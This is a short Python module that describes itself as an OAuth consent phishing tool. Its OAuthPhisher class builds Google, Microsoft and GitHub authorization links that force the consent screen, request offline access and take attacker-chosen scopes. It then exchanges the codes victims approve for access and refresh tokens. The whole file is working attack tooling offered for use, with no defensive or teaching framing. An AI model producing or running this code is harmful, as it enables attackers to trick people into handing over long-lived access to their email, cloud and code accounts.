"""OAuth consent phishing URL generation."""
import requests
from urllib.parse import urlencode
import logging

logger = logging.getLogger(__name__)

class OAuthPhisher:
    def __init__(self, provider: str, client_id: str, redirect_uri: str, scopes: list, client_secret: str = None):
        self.provider = provider
        self.client_id = client_id
        self.redirect_uri = redirect_uri
        self.scopes = scopes
        self.client_secret = client_secret

    def generate_auth_url(self, state: str = None) -> str:
        base_urls = {
            'google': 'https://accounts.google.com/o/oauth2/v2/auth',
            'microsoft': 'https://login.microsoftonline.com/common/oauth2/v2.0/authorize',
            'github': 'https://github.com/login/oauth/authorize'
        }
        params = {
            'client_id': self.client_id,
            'redirect_uri': self.redirect_uri,
            'response_type': 'code',
            'scope': ' '.join(self.scopes),
            'access_type': 'offline',
            'prompt': 'consent'
        }
        if state:
            params['state'] = state
        return f"{base_urls.get(self.provider, '')}?{urlencode(params)}"

    def exchange_code(self, code: str) -> dict:
        token_urls = {
            'google': 'https://oauth2.googleapis.com/token',
            'microsoft': 'https://login.microsoftonline.com/common/oauth2/v2.0/token',
            'github': 'https://github.com/login/oauth/access_token'
        }
        data = {
            'client_id': self.client_id,
            'client_secret': self.client_secret,
            'code': code,
            'redirect_uri': self.redirect_uri,
            'grant_type': 'authorization_code'
        }
        try:
            resp = requests.post(token_urls.get(self.provider, ''), data=data)
            return resp.json()
        except Exception as e:
            logger.error("OAuth token exchange failed: %s", e)
            return {}
